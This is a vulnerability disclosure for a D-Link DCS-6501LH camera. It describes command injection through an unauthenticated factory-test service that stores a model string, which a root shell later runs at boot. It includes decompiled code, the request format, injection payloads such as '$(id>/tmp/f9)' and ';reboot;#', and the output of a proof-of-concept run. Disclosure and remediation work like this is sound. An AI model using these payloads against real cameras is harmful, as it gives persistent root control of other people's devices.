# [CVE-TBD] D-Link DCS-6501LH V3.03.02 OS Command Injection Through a Stored Production-Test Value

## VulDB Submission Fields

- Vendor: D-Link
- Product: DCS-6501LH
- Version or Commit: V3.03.02
- Vulnerability: OS Command Injection (CWE-78)
- Advisory / Exploit URL: replace this with the URL of this directory after copying it to your public repository
- Description:

```
A command injection vulnerability was discovered in D-Link DCS-6501LH firmware v3.03.02. The production-line test server of the main application aoni_ipc (aoni_product_cmd_handle, TCP 8090, no authentication) takes a "customer model" string of up to 16 characters with command 145 and stores it without any validation in /mnt/conf/dev_model on the configuration partition; no other request writes this file. At every later start of aoni_ipc - in normal operation, when the test server no longer exists - mydlink_get_dev_model reads the file into a global variable and mydlink_set_hostname passes the string to a root shell, unquoted, in the command `hostname <stored string>-<MAC address>` (socket_system -> socket_system_server -> system()). Shell metacharacters in the stored string are therefore executed as root at every boot of the camera; the command that starts the mydlink discovery responder contains the same string a second time. The write alone executes nothing: the running application keeps the copy it read at its own start, so the injected command runs only after the application has been started again. Reproduction: with the camera started in production mode, run python3 poc.py <camera-ip> --execute; the script stores the model "$(id>/tmp/f9)", the camera is taken out of production mode and restarted, and the file /tmp/f9 on the camera then holds "uid=0(root) gid=0(root) groups=0(root)". The write requires the production-mode state at the last start of aoni_ipc (a flag file on the SD card or a configuration key) and a connection to the camera's LAN; the execution at the following starts needs no further access. Proposed CVSS:3.1/AV:A/AC:H/PR:N/UI:N/S:U/C:H/I:H/A:H (7.5).
```

---

## Technical Disclosure

### Summary

`aoni_ipc`, the main application of the DCS-6501LH, contains the server used on the production
line to test the camera (TCP 8090, no authentication). One of its commands stores a "customer
model" string in a file on the configuration partition. The string is not validated: not when
it is stored, and not when it is used.

It is used at the other end of the production phase. Every time `aoni_ipc` starts - in normal
operation, when the test server no longer exists - it reads that file and passes the string to a
shell, as root, without quoting:

```
hostname <stored string>-<MAC address>
```

Whatever shell syntax fits into 16 characters runs as root at every start of the camera.

The request that stores the string is not enough by itself. The application reads the file only
while it starts, so the injected command first runs when the camera has been started again -
the state (the stored file) must exist, and a second event (the restart) must follow.

### Affected Product and Firmware

- Vendor: D-Link
- Product: DCS-6501LH (hardware revision C1), mydlink pan & tilt network camera
- Firmware: **V3.03.02**, the newest version published by D-Link for this model
- Upgrade package `DCS6501LH_REVC_FIRMWARE_303B02.zip`, sha256
  `d30c1451f6593b6c02f8b794303311b988c948975ea075ab00ca26f79c21bf58`
- App partition inside the package (`mtd.bin`), sha256
  `73ee66c4bc5323fc9c2242ea7500b718436fc828dbd03848683bc27573844312`
- `/mnt/mtd/aoni_ipc` in that partition, sha256
  `8f010ddcdf27853e3048971e770611d5261b8caa5f53ce8e6b96393b54a2c559`
  (`AONI_IPC Make On Aug  4 2025 18:08:26 V3.03.02`, Ingenic T31, MIPS32r2 little-endian)
- `/mnt/mtd/socket_system_server` in that partition, sha256
  `0e53b190dee93eaa74ef49e2c4d71beda88705e6e90665735b6b5a27898b7a10`
- Other firmware versions and other cameras built on the same application were not tested.

### Vulnerability Details and Root Cause

**1. The writer: the test server stores the string without validation.** Command 145 of
`aoni_product_cmd_handle` (0x0048C824) is `produce_mydlink_customer_model_handle` (0x0048BE9C):

```c
v21 = json_object_get(v9, "CustModel");           /* payload: {"opt": 1, "CustModel": "..."} */
v22 = (const char *)json_string_value(v21);
v24 = strlen(v22);
v25 = 16;
if ( v24 < 0x11 )
  v25 = v24;
strncpy(dest, v22, v25);                          /* at most 16 bytes; no character is rejected */
if ( mydlink_save_dev_info("/mnt/conf/dev_model", dest) )    /* 0x00490C50: fopen "w+", fwrite, sync() */
  -> error reply
sprintf(s, "{\"ret\":true,\"opt\":%d}", v10);
```

The service listens on `0.0.0.0:8090`; the only validation of a request is the frame header and
an 8-bit checksum (`55 AA | type | cmd | len_hi len_lo | payload | checksum`). It exists only
while the camera was in production mode at the moment `aoni_ipc` was started - the missing
authentication of this service is a separate finding; here it is the way in.

**2. The value outlives the production phase.** `mydlink_save_dev_info` (0x00490C50) writes the
string to `/mnt/conf/dev_model` on the configuration partition and calls `sync()`. The path
occurs three times in the application: this write, the read of command 145, and the read at
start described next. Nothing in the application removes the file. The in-process database hands
the value out read-only (`mdb_dev_model_handle`, 0x0049835C: a write is refused with error 1).

**3. The reader: loaded once, while the application starts.**

```c
int mydlink_get_dev_model()                        /* 0x0049111C */
{
  if ( mydlink_get_dev_info("/mnt/conf/dev_model", dword_7888F8, 16) )   /* fopen "rb", fread */
    strcpy(dword_7888F8, "DCS-6501LH");            /* built-in name when there is no usable file */
  COMM_SYSLOG(4, "[%s:%d]Dev model : %s \n", "mydlink_get_dev_model", 579, dword_7888F8);
  return 0;
}
```

The call comes from `mydlink_default_sys_info` (0x0049154C), which `mydlink_params_init`
(0x00492480) runs from `System_Common_init` (0x004725D4), the first thing `main` (0x0044B06C)
does. From then on the application works with the global `dword_7888F8`; it never reads the
file again.

**4. The sink: the string goes to the shell unquoted.** Later in the same start,
`System_Platform_init` calls `pf_mydlink_init` (0x0049799C), which runs in production mode and
in normal mode alike:

```c
int pf_mydlink_init()                              /* 0x0049799C */
{
  ...
  mydlink_set_hostname();                          /* before the production-mode branch */
  ...
  if ( pf_cfg_is_product_mode() ) { RtspServer_set_ip_filter(0); }
  else { mydlink_mdns_init(); ... }

int mydlink_set_hostname()                         /* 0x004970F4 */
{
  char s[260];
  memset(s, 0, 0x100u);
  snprintf(s, 0x100u, "hostname %s-%s", dword_7888F8, byte_788908);
  return socket_system(s);                         /* byte_788908: the MAC address string */
}
```

`socket_system` (0x0046417C) hands the line to a second program through the local socket
`/tmp/socket.domain`; `socket_system_server` reads it and passes it to `system()`. Both programs
run as root.

**5. The same string in a second command.** In normal mode `mydlink_mdns_proc` (0x00496DE0)
builds the service name of the mydlink discovery responder from the same global and starts the
responder through the same path when the network is up or its state changes:

```c
snprintf(v9, 0x40u, "%s-%c%c%c%c", dword_7888F8, byte_788910, byte_788911, byte_788912, byte_788913);
snprintf(s, 0x200u, "mDNSResponderPosix -n %s -t %s -d %s -p %d -b -x %s", v9, ...);
socket_system(s);
```

Further uses read in the code but not executed in the lab are listed under "Observed Results".

### Vulnerable Component / Function / Call Chain

```
[1] camera in production mode ([Production] Enable = 1, or productmode/productmode.sh on the SD card)
    aoni_ipc starts:  System_Platform_init -> product_mode_start -> aoni_product_main
                      -> initAppSockets 0x00481CE4                       [listener 0.0.0.0:8090]
[2] LAN client:      55 AA 00 91 <len> {"opt": 1, "CustModel": "<s>"} <checksum>
                      -> aoni_product_cmd_handle 0x0048C824             [command 145, no authentication]
                      -> produce_mydlink_customer_model_handle 0x0048BE9C
                      -> mydlink_save_dev_info 0x00490C50               [s stored in /mnt/conf/dev_model]
[3] production mode ended; the camera is started again (power-cycle)
    aoni_ipc starts:  main -> System_Common_init 0x004725D4 -> mydlink_params_init 0x00492480
                      -> mydlink_default_sys_info 0x0049154C
                      -> mydlink_get_dev_model 0x0049111C -> global dword_7888F8      [s read, once]
                      main -> System_Platform_init -> pf_mydlink_init 0x0049799C
                      -> mydlink_set_hostname 0x004970F4
                         snprintf("hostname %s-%s", dword_7888F8, byte_788908)
                      -> socket_system 0x0046417C -> /tmp/socket.domain
                      -> socket_system_server: system("hostname <s>-<MAC>")            [root shell]
```

### State Dependency Analysis

| Item | Detail |
|---|---|
| State variable `s` | the stored model string, content of `/mnt/conf/dev_model`, up to 16 characters |
| Storage | configuration partition (file, survives restarts) |
| Writer `W` | `produce_mydlink_customer_model_handle`, command 145 of the production-test server; reachable only while the camera was in production mode when `aoni_ipc` started |
| Reader `R` | `mydlink_get_dev_model` -> global `dword_7888F8`, at the start of `aoni_ipc` |
| Read timing | once, during start (snapshot). A write after that does not change the global |
| Effect timing | the next start of `aoni_ipc`: `mydlink_set_hostname` runs in the same start, after the read |
| Gate | a frame with command 145 is parsed: the camera is in production mode (listener exists) |
| Sink | `system()` in `socket_system_server`, fed by `socket_system` from `mydlink_set_hostname` |

Two state properties have to hold at the same time, in the right order: the file must contain the
string (written through the test server, which needs the production mode), and the application
must be started after the write. A third property follows from the first: the production phase is
a one-time window, but the stored string stays and is used in the phase after it.

### Why Parameter Constraints Are Insufficient

The input constraints are the frame format and a length of at most 16 characters. Any string
that satisfies them is stored. That is not sufficient to reach the sink:

- with the camera in its normal state there is no listener on port 8090: the request fails with
  `connection refused` (verified 3/3) - the production phase is the only window with a writer;
- the state stored while the application runs does not reach the sink in that run: the
  application keeps the value it read at its start, so nothing is executed until it is started
  again (verified 3/3);
- a start without the stored string runs the built-in name only - `hostname DCS-6501LH-<MAC>`,
  no marker (verified 3/3).

The write has no effect of its own; it needs the restart that follows.

### Required Operation Sequence

1. **State**: the camera is put into production mode - `[Production] Enable = 1` in
   `/mnt/conf/SystemConfig.ini`, or an (empty) file `productmode/productmode.sh` in the root
   directory of the camera's SD card - and `aoni_ipc` is started.
2. **Target request**: command 145 with `{"opt": 1, "CustModel": "<string>"}` sent to TCP 8090.
3. **Effect**: production mode ends (flag removed) and the camera is started again.

Step 1 and step 3 are not something a network client can do; they are the precondition. The PoC
script sends the request of step 2; with `--execute` it also shows step 3, pausing for the
operator at steps 1, 3 and 5.

### Counterfactual Validation

Emulated camera, three rounds, the application started only by the firmware's own boot chain:

| Group | Sequence | Result (3/3) |
|---|---|---|
| A | normal mode from the start -> same frame as in B | `Connection refused`, nothing stored |
| C | production mode -> start again in normal mode, **no write** | no marker; `Dev model : DCS-6501LH` |
| D | production mode -> write -> **no restart** | string stored (file 14 bytes, read back by command 145), no marker |
| B | production mode -> write -> start again in normal mode | marker file present with `uid=0(root)`; `Dev model : $(id>/tmp/f18)`; port 8090 closed |
| restore | production mode -> write `""` -> start again in normal mode | `Dev model : DCS-6501LH` (one run) |

### Deduplication Record

| Source | Query | Result |
|---|---|---|
| NVD API 2.0 | `DCS-6501LH` | 7 records: CVE-2026-113735, CVE-2026-125079 (credentials), CVE-2026-145890 to CVE-2026-145894 (RTSP server and StreamProxy memory errors). None about stored configuration values reaching a shell |
| NVD API 2.0 | `aoni_ipc` | 3 records: CVE-2026-145891, CVE-2026-145893, CVE-2026-145894 (memory errors, listed above) |
| NVD API 2.0 | `D-Link mydlink camera OS command injection`, `D-Link camera factory test command injection`, `mydlink device agent`, `D-Link production mode hostname` | 0 records each |
| VulDB (web search) | DCS-6501LH | the same CVEs in the search summary (the full text is not accessible to this client); nothing about the production-test service or stored values |
| GitHub code search | `"produce_mydlink_customer_model_handle"`, `"mydlink_set_hostname"`, `"/mnt/conf/dev_model"`, `"mydlink_get_dev_model"` | 0 hits each |
| GitHub code search | `"wifi_test wlan0 country"` | 48 hits, all in the sources of the WiFi driver package of the SoC (the `wifi_test` tool itself); no D-Link firmware analysis |

### Authentication Requirements and Attack Conditions

- No authentication of any kind is required for the request: neither a credential nor a source
  address is checked on TCP 8090.
- Preconditions: (1) the camera was in production mode when `aoni_ipc` last started, so that the
  request can be sent; (2) the attacker can reach the camera's LAN at that time; (3) the camera
  is started again afterwards - a power-cycle, which every camera goes through.
- No user interaction is needed once the preconditions hold. The injected command runs at every
  following start, without the attacker being present.

### Proof of Concept and Reproduction

`poc.py` in this directory. The default run changes nothing that remains: it reads the stored
model, stores the 12-character marker `$(id>/tmp/f9)` (at the next start that would create one
file in the RAM file system of the camera, holding the output of `id`), reads it back, and
writes the previous value straight back. With `--execute` the marker stays stored until the
last step, so that the operator can restart the camera in between and see the command run.

```
python3 poc.py <camera-ip> [--port 8090] [--execute] [--yes]
```

The script stops before step 1 (with `--execute` also before steps 3 and 5); the operator
changes the state of the camera in between.

Default run on the emulated camera:

```
[step 0] control: the service before the state exists
    read            -> connect failed: Connection refused
[step 1] state: create productmode/productmode.sh on the camera's SD card
           (or [Production] Enable = 1 in its configuration) and power-cycle the camera
    press Enter when done ...

[step 2] target request: read the stored model, then store the marker string
    read            -> replied {"ret":true,"opt":0, "CustModel":"" }
    write           -> replied {"ret":true,"opt":1}
    read again      -> replied {"ret":true,"opt":0, "CustModel":"$(id>/tmp/f9)" }
    the camera stored '$(id>/tmp/f9)' unfiltered; at its next start the firmware would run
    as root:  hostname $(id>/tmp/f9)-<MAC>
    restore         -> replied {"ret":true,"opt":1}
    read            -> replied {"ret":true,"opt":0, "CustModel":"" }

RESULT: command injection string accepted by the factory-test service without
        authentication (CWE-78 at the next start of the application).
        The previous model name '' is stored again; nothing remains changed.
        Run with --execute to see the command run at the next start.
```

The same camera with `--execute`:

```
[step 0] control: the service before the state exists
    read            -> connect failed: Connection refused
[step 1] state: create productmode/productmode.sh on the camera's SD card
           (or [Production] Enable = 1 in its configuration) and power-cycle the camera
    press Enter when done ...

[step 2] target request: read the stored model, then store the marker string
    read            -> replied {"ret":true,"opt":0, "CustModel":"" }
    write           -> replied {"ret":true,"opt":1}
    read again      -> replied {"ret":true,"opt":0, "CustModel":"$(id>/tmp/f9)" }
    the camera stored '$(id>/tmp/f9)' unfiltered; at its next start the firmware would run
    as root:  hostname $(id>/tmp/f9)-<MAC>
    The marker stays stored until step 5.
[step 3] effect: remove the SD-card flag (or set Enable = 0), power-cycle the camera
           and wait until it has started
    press Enter when done ...

[step 4] result
    read            -> connect failed: Connection refused
    at this start the firmware ran:  hostname $(id>/tmp/f9)-<MAC>
    i.e. as root:  hostname $(id>/tmp/f9)-<MAC>
    On the camera's shell (serial console):  cat /tmp/f9
    expected:  uid=0(root) gid=0(root) groups=0(root)
    A side effect visible on the LAN: the same string is placed into the command
    that starts the mydlink discovery responder, so the camera now advertises
    itself as "-<last four digits of the MAC>" with an empty model, instead of
    "DCS-6501LH-<last four digits>" and model=DCS-6501LH.

RESULT: stored string executed by the shell at start: see /tmp/f9 on the camera

[step 5] restore: put the camera into production mode again (SD-card flag) and
           power-cycle it; the previous model name '' is then written back
    press Enter when done ...

    restore         -> replied {"ret":true,"opt":1}
    remove the SD-card flag and power-cycle once more to return to normal mode
```

During that run the lab read the following on the emulated camera after step 3: the file
`/tmp/f9` held `uid=0 gid=0(root) groups=0(root)`, the start-up line of the application was
`Dev model : $(id>/tmp/f9)`, and port 8090 was closed. After step 5 the stored file was empty
again. In the default run the stored file was likewise empty after step 2, and no marker
existed.

How the state was reproduced for the test: on an emulated camera (next section) the file
`/mnt/sd_card/productmode/productmode.sh` was created or `[Production] Enable = 1` was set in
`SystemConfig.ini`, and the application was started.

### Observed Results and Evidence

The firmware was run in an emulated environment (chroot into the extracted firmware under
`qemu-mipsel-static`; private mount, PID, network, UTS and IPC namespaces on a lab host). The
tested `socket_system_server` is the shipped file. `aoni_ipc` is the test copy used for the
other findings of this firmware (HAL initialisation and seven stream accessors stubbed because
the lab has no ISP; the addresses above are those of the shipped binary).

Round 1 of the counterfactuals, raw log of the experiment driver; the marker string is
`$(id>/tmp/f18)`:

```
[C] boot, production mode, nothing written: 554: 1 8090: 1
C r1 | stored model before: no file (built-in model name DCS-6501LH is used)
C r1 | restart in normal mode (effect step without the stored string): 554: 1 8090: 0
C r1 | normal mode: absent   [expected: absent]
[D] boot, production mode: 554: 1 8090: 1
D r1 | stored model before: no file (built-in model name DCS-6501LH is used)
D r1 | read  145 opt 0: cmd=145 len=37 checksum_ok=True body={"ret":true,"opt":0, "CustModel":"" }
D r1 | write 145 opt 1 CustModel='$(id>/tmp/f18)': cmd=145 len=20 checksum_ok=True body={"ret":true,"opt":1}
D r1 | stored model now: 14 bytes: '$(id>/tmp/f18)'
D r1 | read  145 opt 0: cmd=145 len=51 checksum_ok=True body={"ret":true,"opt":0, "CustModel":"$(id>/tmp/f18)" }
D r1 | state written, camera NOT restarted: marker absent   [expected: absent]
[B] restart in normal mode (effect step; the production server does not exist there): 554: 1 8090: 0
B r1 | marker /tmp/f18 inside the emulation: present: uid=0 gid=0(root) groups=0(root)
B r1 | model loaded at start (console of the main application): Dev model : $(id>/tmp/f18)
B r1 | output of the start-up command (hostname ran with the substituted string): hostname [-sidf] [HOSTNAME | -F FILE]
A r1 | the same write in normal mode: no connection: [Errno 111] Connection refused   [expected: no connection]
```

Rounds 2 and 3 are identical. The last line of group B is the usage text of the camera's
`hostname` program: after the shell replaced `$(id>/tmp/f18)` by its (empty) output, the program
received an argument that starts with a dash. The substitution itself is what created the
marker file, as root.

The second use of the string, observed with the mydlink agents running (lab certificate
present), command line of the discovery responder as the firmware started it:

```
nothing stored : mDNSResponderPosix -n DCS-6501LH-0000 -t _dcp._tcp -d local. -p 8080 -b -x mac=<MAC> model=DCS-6501LH hw_ver=C1 fw_ver=3.03.02 ...
marker stored  : mDNSResponderPosix -n -0000 -t _dcp._tcp -d local. -p 8080 -b -x mac=<MAC> model= hw_ver=C1 fw_ver=3.03.02 md_ver=3.6.27-b01
```

With the marker stored, the responder's service name has lost its model prefix and its TXT
record has an empty `model` - the shell substituted the string in this command line as well.

Restoring: command 145 with `CustModel: ""` leaves an empty file; at the next start
`mydlink_get_dev_info` reads fewer than two bytes, the built-in name is used
(`Dev model : DCS-6501LH`) and the hostname command is the original again.

Read in the code, not executed in the lab:

| Stored by | Used in |
|---|---|
| command 145 `CustModel` | `udhcpc -o -x hostname:<model> ...` (`network_build_special_dhcp_pack`, 0x0046CCBC); `echo -n "<model>-<MAC>" > /tmp/tmp_pwd` (`mydlink_set_root_pwd`, inside double quotes); `snprintf(s, 0x80, <model>)` - the string is the format - in `mdb_dev_model_handle` 0x0049835C, the handler of `mdb get dev_model` |
| command 143 `country_code` (at most 12 characters, `/mnt/conf/country_code`) | `wifi_test wlan0 country <code>` at every start of the WiFi station (`network_wifi_sta_up`, 0x0046C294) |
| command 5, key `mac` (`/mnt/conf/dev_mac`, 12 characters) | second operand of the same `hostname` line and of the responder command (`mydlink_set_dev_mac`, 0x004912BC) |
| command 139 `pin_code` (at most 10 characters) | `echo -n <name><pin><challenge> \| md5sum \| awk '{print $1}'` when the Bluetooth setup server starts (`get_unlock_key`, 0x004ABDC0) |

The camera is a Wi-Fi model that is set up over Bluetooth, so these paths exist on the device;
the emulation has neither a radio nor a Bluetooth controller.

Not tested: a physical camera, and other firmware versions.

### Security Impact

A string of up to 16 characters is executed by a root shell at every start of the camera. The
demonstration uses a harmless marker. Any shell fragment that fits is available - `;reboot;#`
(9 characters) alone would turn every start into a reboot loop. The line is built from two
stored strings (the model, 16 characters, and the MAC string, 12 characters - see the table
above), both written by the same test server, and the responder command executes the stored
model a second time.

The camera is a root shell to whoever reached it once during its production phase, and it stays
that way: the value is on the configuration partition, the test server is gone in normal
operation, and nothing in the normal phase rewrites the file.

A damaged model name also makes the camera advertise itself under a wrong name on the LAN.

### CWE and CVSS Vector

- CWE-78: Improper Neutralization of Special Elements used in an OS Command ("OS Command
  Injection")
- CVSS:3.1/AV:A/AC:H/PR:N/UI:N/S:U/C:H/I:H/A:H - 7.5 (High)

`AC:H` stands for the precondition (the camera must be in production mode for the write, and
must be started again); `C:H`, `I:H` and `A:H` for root command execution that repeats at every
start.

### Related CVEs / Novelty Analysis

Seven vulnerabilities are published for this firmware version, none about the production-test
service or stored values:

- CVE-2026-113735 - predictable root password derived from the MAC address
  (`mydlink_set_root_pwd`); the function appears here only as another reader of the stored model.
- CVE-2026-125079 - hard-coded default PIN.
- CVE-2026-145890 to CVE-2026-145894 - memory errors in the RTSP server and the StreamProxy.

The missing authentication of the production-test server is a separate finding (CWE-306) with
the same entry point. It covers what the handlers do directly; this one is the lack of
neutralisation combined with the later shell use. Fixing the authentication would not remove the
injection on a camera whose configuration partition already holds such a string; fixing the
shell use would not close the test server.

### Suggested Remediation

- Never build a shell command from a stored string. Set the hostname with `sethostname(2)` and
  start the responder with `execv`-style calls and an argument vector.
- If a shell is unavoidable, pass stored values through strict validation (an allow-list such as
  letters, digits, dot and dash) and quote them for the shell.
- Validate every value the production-test server stores (`CustModel`, `country_code`, `mac`,
  `pin_code`) against the character set its consumer expects.
- Delete the values that only the production phase needs when the phase ends, and do not ship
  the production-test server in retail firmware.

### Disclosure Status

- Reported to the vendor: yes.
- CVE assigned: no (CVE-TBD).
- Public disclosure: this directory only; no public advisory yet.
